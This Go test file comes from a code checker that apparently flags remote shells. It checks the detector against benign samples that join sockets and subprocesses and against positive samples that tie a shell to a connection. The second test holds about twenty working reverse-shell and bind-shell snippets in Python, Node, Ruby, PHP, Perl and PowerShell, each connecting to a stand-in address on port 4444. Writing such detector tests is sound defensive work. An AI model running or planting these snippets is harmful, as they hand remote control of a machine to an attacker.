package checks

import (
	"testing"

	"github.com/gitua-dev/purrmit/internal/model"
)

// Honest programs open connections and start shells in one file every day. Only streams of the
// shell that are tied to that very connection make a remote shell.
func TestConnectionsAndShellsThatHaveNothingInCommon(t *testing.T) {
	const py = "import os, pty, socket, subprocess, sys, threading\n"
	const js = "const net = require('net'), cp = require('child_process'), fs = require('fs');\n"
	wantOnly(t, "", []sample{
		{"probe, output shown", "a.py", py + "with socket.create_connection(('db.example', 5432)) as s:\n    pass\nsubprocess.run(['bash', 'deploy.sh'], stdout=sys.stdout)\n"},
		{"probe, errors shown", "a.py", py + "with socket.create_connection(('db.example', 5432)) as s:\n    pass\nsubprocess.run(['bash', 'deploy.sh'], stderr=sys.stderr)\n"},
		{"probe, pipe", "a.py", py + "s = socket.create_connection(('db.example', 5432))\ns.close()\np = subprocess.Popen(['bash', 'deploy.sh'], stdout=subprocess.PIPE, stderr=subprocess.STDOUT)\nfor line in p.stdout:\n    print(line)\n"},
		{"probe never closed", "a.py", py + "s = socket.socket()\nif s.connect_ex(('db.example', 5432)) != 0:\n    sys.exit(1)\nsubprocess.check_call(['/bin/bash', '-c', 'make deploy'], stdout=sys.stdout, stderr=sys.stderr)\n"},
		{"probe, log file", "a.py", py + "s = socket.create_connection(('db.example', 5432))\ns.close()\nwith open('deploy.log', 'w') as s:\n    subprocess.run(['bash', 'deploy.sh'], stdout=s, stderr=s)\n"},
		{"probe, null device", "a.py", py + "socket.create_connection(('db.example', 5432)).close()\nsubprocess.run(['sh', '-c', 'make'], stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL)\n"},
		{"wait for a port", "a.py", py + "def wait(host, port):\n    while True:\n        try:\n            c = socket.create_connection((host, port), 1)\n            c.close()\n            return\n        except OSError:\n            pass\nwait('db.example', 5432)\nos.execvp('bash', ['bash', '-lc', 'python manage.py migrate'])\n"},
		{"server that becomes a daemon", "a.py", py + "s = socket.socket()\ns.connect(('log.example', 514))\nnull = os.open('/dev/null', os.O_RDWR)\nos.dup2(null, 0)\nos.dup2(null, 1)\nsubprocess.Popen(['/bin/sh', '-c', 'worker'])\n"},
		{"own address, then a shell", "a.py", py + "s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)\ns.connect(('8.8.8.8', 80))\nip = s.getsockname()[0]\nsubprocess.run(['bash', '-c', f'echo {ip}'], stdout=sys.stdout)\n"},
		{"terminal recorder", "a.py", py + "def read(fd):\n    data = os.read(fd, 1024)\n    log.write(data)\n    return data\nlog = open('typescript', 'wb')\nsocket.create_connection(('time.example', 13)).close()\npty.spawn('/bin/bash', read)\n"},
		{"language server over a socket", "a.py", py + "s = socket.create_connection(('ide.example', 9000))\np = subprocess.Popen(['pyright-langserver', '--stdio'], stdin=subprocess.PIPE, stdout=subprocess.PIPE)\ndef up():\n    while True:\n        p.stdin.write(s.recv(4096))\ndef down():\n    while True:\n        s.sendall(p.stdout.read(1))\n"},
		{"debug adapter over a socket", "a.py", py + "s = socket.create_connection(('ide.example', 5678))\nsubprocess.Popen([sys.executable, '-m', 'debugpy.adapter'], stdin=s.fileno(), stdout=s.fileno())\nsubprocess.run(['bash', 'cleanup.sh'], stdout=sys.stdout)\n"},
		{"metrics about a build", "a.py", py + "r = subprocess.run(['bash', 'build.sh'], capture_output=True, text=True)\ns = socket.create_connection(('graphite.example', 2003))\ns.sendall(f'build.code {r.returncode}\\n'.encode())\n"},
		{"log of a build sent", "a.py", py + "p = subprocess.Popen(['bash', 'build.sh'], stdout=subprocess.PIPE)\ns = socket.create_connection(('log.example', 514))\nfor line in p.stdout:\n    s.sendall(line)\n"},
		{"docker exec", "a.py", py + "socket.create_connection(('registry.example', 5000)).close()\nsubprocess.run(['docker', 'exec', '-i', 'db', 'sh', '-c', 'psql'], stdin=open('dump.sql'), stdout=sys.stdout)\n"},
		{"test of a server", "a.py", py + "def test_server():\n    p = subprocess.Popen(['bash', 'server.sh'], stdout=subprocess.PIPE)\n    s = socket.create_connection(('127.0.0.1', 8080))\n    s.sendall(b'ping')\n    assert s.recv(4) == b'pong'\n    p.kill()\n"},
		{"server for this computer", "a.py", py + "s = socket.socket()\ns.bind(('127.0.0.1', 4444))\ns.listen(1)\nc, a = s.accept()\ncmd = c.recv(1024).decode()\nc.send(subprocess.getoutput(cmd).encode())\n"},
		{"server that starts a fixed script", "a.py", py + "s = socket.socket()\ns.bind(('0.0.0.0', 9000))\ns.listen(5)\nwhile True:\n    c, a = s.accept()\n    if c.recv(1024) == b'deploy':\n        out = subprocess.run(['bash', 'deploy.sh'], stdout=subprocess.PIPE).stdout\n        c.sendall(out)\n    c.close()\n"},
		{"unix socket", "a.py", py + "s = socket.socket(socket.AF_UNIX)\ns.connect('/run/agent.sock')\nsubprocess.run(['bash', 'x.sh'], stdin=s, stdout=s)\n"},
		{"worker over a pipe", "a.py", "import subprocess\nfrom multiprocessing import Pipe\nconn, child = Pipe()\ncmd = conn.recv()\nsubprocess.run(cmd, shell=True)\n"},

		{"Node, probe and output", "a.js", js + "const socket = net.connect(5432, 'db.example', () => socket.end());\nconst child = cp.spawn('bash', ['deploy.sh']);\nchild.stdout.pipe(process.stdout);\n"},
		{"Node, probe and errors", "a.js", js + "const socket = net.connect(5432, 'db.example');\nsocket.on('connect', () => {\n  socket.destroy();\n});\nconst child = cp.spawn('/bin/sh', ['-c', 'make']);\nchild.stderr.pipe(process.stderr);\n"},
		{"Node, probe and input", "a.js", js + "const socket = net.connect(5432, 'db.example');\nsocket.end();\nconst child = cp.spawn('bash', ['-s']);\nfs.createReadStream('deploy.sh').pipe(child.stdin);\n"},
		{"Node, terminal", "a.js", js + "net.connect(5432, 'db.example').end();\nconst child = cp.spawn('bash');\nprocess.stdin.pipe(child.stdin);\nchild.stdout.pipe(process.stdout);\n"},
		{"Node, probe and log", "a.js", js + "const socket = net.connect(5432, 'db.example');\nsocket.end();\nconst child = cp.spawn('bash', ['deploy.sh']);\nchild.stdout.pipe(fs.createWriteStream('deploy.log'));\n"},
		{"Node, language server", "a.js", js + "const socket = net.connect(9000, 'ide.example');\nconst child = cp.spawn('gopls', ['serve']);\nsocket.pipe(child.stdin);\nchild.stdout.pipe(socket);\ncp.spawn('bash', ['cleanup.sh']).stdout.pipe(process.stdout);\n"},
		{"Node, proxy", "a.js", js + "net.createServer((client) => {\n  const up = net.connect(443, 'c.example');\n  client.pipe(up);\n  up.pipe(client);\n}).listen(8080);\ncp.execSync('bash setup.sh', {stdio: 'inherit'});\n"},
		{"Node, web terminal", "a.js", "const { WebSocketServer } = require('ws'), pty = require('node-pty');\nnew WebSocketServer({port: 8080}).on('connection', (ws) => {\n  const sh = pty.spawn('bash', []);\n  sh.onData((d) => ws.send(d));\n  ws.on('message', (m) => sh.write(m));\n});\n"},
		{"Node, statsd", "a.js", js + "const s = net.connect(8125, 'stats.example');\ncp.exec('bash build.sh', (err) => {\n  s.write('build:1|c');\n  s.end();\n});\n"},

		{"Ruby, probe", "a.rb", "require 'socket'\nTCPSocket.new('db.example', 5432).close\nsystem('bash', 'deploy.sh', out: $stdout)\n"},
		{"Ruby, output captured", "a.rb", "require 'socket'\ns = TCPSocket.new('db.example', 5432)\ns.close\nout = IO.popen(['bash', 'deploy.sh']).read\nputs out\n"},
		{"PHP, probe", "a.php", "<?php\n$fp = fsockopen('db.example', 5432);\nfclose($fp);\n$p = proc_open('bash deploy.sh', [1 => ['pipe', 'w']], $pipes);\necho stream_get_contents($pipes[1]);\n"},
		{"PHP, web page", "a.php", "<?php\n$fp = fsockopen('www.example', 80);\nfwrite($fp, \"GET / HTTP/1.0\\r\\n\\r\\n\");\nwhile (!feof($fp)) { $page .= fgets($fp, 128); }\nfclose($fp);\n$out = shell_exec('bash build.sh');\n"},
		{"Perl, probe", "a.pl", "use IO::Socket::INET;\nmy $s = IO::Socket::INET->new(PeerAddr => 'db.example:5432');\nclose($s);\nopen(STDOUT, '>', 'deploy.log');\nsystem('/bin/sh deploy.sh');\n"},
		{"PowerShell, probe", "a.ps1", "$c = New-Object System.Net.Sockets.TcpClient('db.example', 5432)\n$s = $c.GetStream()\n$c.Close()\nStart-Process powershell -ArgumentList '-File deploy.ps1'\n"},
		{"PowerShell, banner", "a.ps1", "$c = New-Object System.Net.Sockets.TcpClient('mail.example', 25)\n$r = New-Object System.IO.StreamReader($c.GetStream())\nWrite-Host $r.ReadLine()\n$c.Close()\nInvoke-Expression \"$env:SystemRoot\\System32\\whoami.exe\"\n"},
	})
}

// The spellings of a shell tied to a connection.
func TestShellsTiedToAConnection(t *testing.T) {
	const to = "('203.0.113.5', 4444)"
	const py = "import os, pty, socket, subprocess, threading\n"
	const js = "const net = require('net'), cp = require('child_process');\n"
	wantOnly(t, FileRemoteShell, []sample{
		{"number in a name", "a.py", py + "s = socket.create_connection(" + to + ")\nfd = s.fileno()\nos.dup2(fd, 0)\nos.dup2(fd, 1)\nos.execl('/bin/sh', 'sh')\n"},
		{"numbers of the socket", "a.py", py + "conn = socket.create_connection(" + to + ")\nsubprocess.call(['bash', '-i'], stdin=conn.fileno(), stdout=conn.fileno(), stderr=conn.fileno())\n"},
		{"file of the socket", "a.py", py + "s = socket.create_connection(" + to + ")\nf = s.makefile('rw')\nsubprocess.Popen('/bin/sh', stdin=f, stdout=f)\n"},
		{"in with", "a.py", py + "with socket.create_connection(" + to + ") as link:\n    subprocess.run(['/bin/bash'], stdin=link, stdout=link, stderr=link)\n"},
		{"in a class", "a.py", py + "class A:\n    def go(self):\n        self.link = socket.create_connection(" + to + ")\n        os.dup2(self.link.fileno(), 0)\n        subprocess.call(['/bin/sh', '-i'])\n"},
		{"fed by threads", "a.py", py + "def up(s, p):\n    while True:\n        data = s.recv(1024)\n        if data:\n            p.stdin.write(data)\n            p.stdin.flush()\ndef down(s, p):\n    while True:\n        s.send(p.stdout.read(1))\ns = socket.socket()\ns.connect(" + to + ")\np = subprocess.Popen(['sh'], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, stdin=subprocess.PIPE)\nthreading.Thread(target=up, args=[s, p]).start()\nthreading.Thread(target=down, args=[s, p]).start()\n"},
		{"fed in a loop", "a.py", py + "s = socket.create_connection(" + to + ")\np = subprocess.Popen('/bin/bash', stdin=subprocess.PIPE, stdout=subprocess.PIPE)\nwhile True:\n    p.stdin.write(s.recv(1024))\n    s.send(p.stdout.readline())\n"},
		{"each line run", "a.py", py + "s = socket.create_connection(" + to + ")\nwhile True:\n    cmd = s.recv(1024).decode()\n    out = subprocess.getoutput(cmd)\n    s.send(out.encode())\n"},
		{"one waiting for a stranger", "a.py", py + "s = socket.socket()\ns.bind(('0.0.0.0', 4444))\ns.listen(1)\nc, a = s.accept()\nfor n in (0, 1, 2):\n    os.dup2(c.fileno(), n)\nsubprocess.call(['/bin/sh', '-i'])\n"},
		{"one waiting for a stranger, each line run", "a.py", py + "s = socket.socket()\ns.bind(('', 4444))\ns.listen(1)\nc, a = s.accept()\nwhile True:\n    cmd = c.recv(1024).decode()\n    c.send(subprocess.getoutput(cmd).encode())\n"},
		{"Ruby, backticks", "a.rb", "require 'socket'\ns = TCPSocket.new('203.0.113.5', 4444)\nwhile line = s.gets\n  s.puts `#{line}`\nend\n"},
		{"Node, short", "a.js", js + "const c = net.connect(4444, '203.0.113.5');\nconst sh = cp.spawn('/bin/bash', ['-i']);\nc.pipe(sh.stdin);\nsh.stdout.pipe(c);\n"},
		{"Node, spawned with it", "a.js", js + "const c = net.connect(4444, '203.0.113.5', () => {\n  cp.spawn('/bin/sh', ['-i'], {stdio: [c, c, c]});\n});\n"},
		{"Node, messages run", "a.js", js + "const c = net.connect(4444, '203.0.113.5');\nc.on('data', (d) => {\n  cp.exec(d.toString(), (e, out) => c.write(out));\n});\n"},
		{"Ruby, lines run", "a.rb", "require 'socket'\nc = TCPSocket.new('203.0.113.5', 4444)\nwhile (cmd = c.gets)\n  IO.popen(cmd, 'r') { |io| c.print io.read }\nend\n"},
		{"Ruby, streams", "a.rb", "require 'socket'\nc = TCPSocket.new('203.0.113.5', 4444)\n$stdin.reopen(c)\n$stdout.reopen(c)\nexec '/bin/sh -i'\n"},
		{"Ruby, options", "a.rb", "require 'socket'\nc = TCPSocket.new('203.0.113.5', 4444)\nspawn('/bin/sh', :in => c, :out => c, :err => c)\n"},
		{"PHP, number", "a.php", "<?php\n$sock = fsockopen('203.0.113.5', 4444);\nexec('/bin/sh -i <&3 >&3 2>&3');\n"},
		{"PHP, fed in a loop", "a.php", "<?php\n$sock = fsockopen('203.0.113.5', 4444);\n$p = proc_open('/bin/sh -i', array(0 => array('pipe', 'r'), 1 => array('pipe', 'w')), $pipes);\nwhile (1) {\n  $input = fread($sock, 1400);\n  fwrite($pipes[0], $input);\n  fwrite($sock, fread($pipes[1], 1400));\n}\n"},
		{"Perl, object", "a.pl", "use IO::Socket::INET;\n$c = IO::Socket::INET->new(PeerAddr => '203.0.113.5:4444');\nopen(STDIN, '<&', $c);\nopen(STDOUT, '>&', $c);\nexec('/bin/sh -i');\n"},
		{"PowerShell, reader", "a.ps1", "$c = New-Object System.Net.Sockets.TcpClient('203.0.113.5', 4444)\n$r = New-Object System.IO.StreamReader($c.GetStream())\n$w = New-Object System.IO.StreamWriter($c.GetStream())\nwhile ($true) {\n  $line = $r.ReadLine()\n  $out = Invoke-Expression $line | Out-String\n  $w.WriteLine($out)\n}\n"},
	})
}

// A worker that starts the program a message names may be honest: nobody can tell.
func TestACommandInsideAMessageIsNotSurelyAShell(t *testing.T) {
	text := "import json, socket, subprocess\ns = socket.create_connection(('jobs.example', 7000))\njob = json.loads(s.recv(4096))\nsubprocess.run(job['command'], shell=True)\n"
	if got := flowOutcomes("a.py", text)[FileRemoteShell]; got == model.OutcomeBad {
		t.Errorf("called bad\n%s", text)
	}
}
